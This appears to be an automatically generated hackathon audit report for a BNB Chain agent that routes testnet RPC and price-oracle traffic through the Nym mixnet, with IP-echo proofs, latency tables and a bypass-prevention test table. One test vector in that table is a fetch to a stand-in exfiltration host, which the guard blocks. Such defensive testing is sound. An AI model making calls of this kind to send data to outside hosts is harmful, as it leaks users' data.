# MixGuard BNB Agent — Nym Mixnet Routing & Privacy Audit Report

- **Generated At**: `2026-12-20T01:49:48.876Z`
- **Measurement Kind**: `REAL_NYM_MIXNET_LIVE` (`REAL_NYM_MIXNET`)
- **Runtime**: Node.js `v24.18.0` · `@nymproject/mix-fetch@3.1.2`
- **Nym Tunnel Config**: `forceTls=true`, `coverTraffic=true`, `poissonTraffic=true`, Cold Start `17383 ms`
- **Overall Verdict**: **PASS**

## 1. Source-IP Positive Proof (Echo Comparison)

| Path | Echo Service | Observed Source IP | Latency | Result |
| :--- | :--- | :--- | ---: | :--- |
| **Nym Mixnet (3-Hop Sphinx + IPR)** | `https://api.ipify.org?format=json` | `194.182.172.173` | 7042 ms | Routed via Nym IPR Exit |
| **Direct Clearnet Baseline** | `https://api.ipify.org?format=json` | `34.4.213.xxx` | 1102 ms | IP Diverged (PASS) |

## 2. Network-Flow Coverage Matrix (100% App Coverage)

| Flow ID | Business Flow | Route | Endpoint | BNB Stack Used |
| :--- | :--- | :--- | :--- | :--- |
| `bsc_rpc_query` | BSC Testnet RPC & BEP-20 Read Query | **nym-mixnet** | `https://bsc-testnet-rpc.publicnode.com` | viem/chains (bscTestnet), BSC JSON-RPC (eth_blockNumber, eth_gasPrice, eth_getBalance, eth_call), BEP-20 ABI |
| `bsc_private_tx_builder` | Offline EIP-155 / EIP-712 Signing & Private Tx Simulation | **nym-mixnet** | `https://bsc-testnet-rpc.publicnode.com` | EIP-155 (chainId 97), EIP-712 Typed Data, eth_getTransactionCount, eth_estimateGas, viem local signer |
| `agent_contract_intel` | AI Agent Contract Bytecode & Gas Intelligence | **nym-mixnet** | `https://bsc-testnet-rpc.publicnode.com` | eth_getCode, eth_gasPrice, BEP-20 introspection, MCP stdio Agent Tool |
| `bnb_defi_oracle_price` | Off-Chain BNB/USD Oracle Quote (DeFiLlama) | **nym-mixnet** | `https://coins.llama.fi/prices/current/coingecko:binancecoin` | BNB native gas-to-USD valuation for BSC transaction policy |
| `source_ip_echo` | Source-IP Egress Verification Probe | **nym-mixnet** | `https://api.ipify.org?format=json` | Positive routing proof per Nym integration guide |

### Explicit Clearnet Exceptions

| Exception ID | Endpoint | Why Required | Mitigation |
| :--- | :--- | :--- | :--- |
| `nym-directory-and-entry-gateway` | `https://validator.nymtech.net/* & wss://<nym-entry-gateway>:9001` | Required bootstrap directory lookup and outer WebSocket tunnel to the Nym entry gateway. | forceTls: true, 3-hop Sphinx onion encryption, Poisson pacing, and Nym cover traffic remain enabled by default. |
| `local-loopback-ipc` | `stdio / 127.0.0.1 (optional local nym-socks5-client)` | Local MCP stdio communication or optional local nym-socks5-client daemon socket. | Bound strictly to 127.0.0.1 or process stdio; remote IP literals are blocked by MixGuard. |
| `benchmark-direct-baseline` | `Selected benchmark URLs ONLY when --allow-direct-baseline is explicitly passed` | Required by the hackathon routing report to compare Direct Clearnet vs Nym Mixnet source IP and latency. | Disabled by default in all normal agent/MCP operations; explicitly suspended only during the labeled baseline probe. |

## 3. End-to-End BNB Chain Flow Latency Comparison (Clearnet vs Nym Mixnet)

| Business Flow | Samples | Clearnet P50 / P95 / P99 (ms) | Nym Mixnet P50 / P95 / P99 (ms) | Mixnet Overhead (P50) |
| :--- | ---: | ---: | ---: | ---: |
| Flow 1: BSC Testnet RPC & BEP-20 Query | 3 | 399 / 1228 / 1228 | 1024 / 12596 / 12596 | +625 ms (2.57x) |
| Flow 2: Offline EIP-155 Signing & Private Tx Simulation | 3 | 395 / 485 / 485 | 981 / 1038 / 1038 | +586 ms (2.48x) |
| Flow 3: AI Agent Contract Bytecode & Gas Intelligence | 3 | 699 / 1624 / 1624 | 3494 / 7690 / 7690 | +2795 ms (5x) |
| Flow 4: Off-Chain BNB/USD Oracle Quote (DeFiLlama) | 3 | 243 / 250 / 250 | 878 / 945 / 945 | +635 ms (3.61x) |

## 4. Bypass Detection & Fail-Closed Prevention Audit

- **Active Injection Checks Passed**: `5/5`
- **Direct OS Socket Leaks (`net.client.socket`)**: `0`

| Test ID | Attack Vector | Reason Code | Status |
| :--- | :--- | :--- | :--- |
| `direct_clearnet_fetch_blocked` | `globalThis.fetch('https://bsc-testnet-rpc.publicnode.com')` | `DIRECT_FETCH_BYPASS_BLOCKED` | BLOCKED (PASS) |
| `plaintext_http_blocked` | `transport.fetch("http://bsc-testnet-rpc.publicnode.com")` | `PLAINTEXT_HTTP_FORBIDDEN` | BLOCKED (PASS) |
| `ipv6_literal_blocked` | `transport.fetch("https://[2606:4700:4700::1111]/dns-query")` | `IPV6_FORBIDDEN` | BLOCKED (PASS) |
| `unauthorized_host_blocked` | `transport.fetch("https://evil-exfil.example.org/collect")` | `HOST_NOT_ALLOWLISTED` | BLOCKED (PASS) |
| `tunnel_down_fail_closed` | `disconnectedTransport.fetch(BSC_TESTNET_RPC)` | `TUNNEL_NOT_READY` | BLOCKED (PASS) |

## 5. BNB Chain Stack Verification

- **Network**: BNB Smart Chain Testnet (chainId 97)
- **Sample Live Block Height**: `149491831`
- **BEP-20 Contract Inspected**: `WBNB (0xae13d989daC2f0dEbFf460aC112a837C89BAa7cd)`
- **EIP-155 Offline Transaction Recovery**: `true`
- **EIP-712 Structured Agent Intent Verification**: `true`

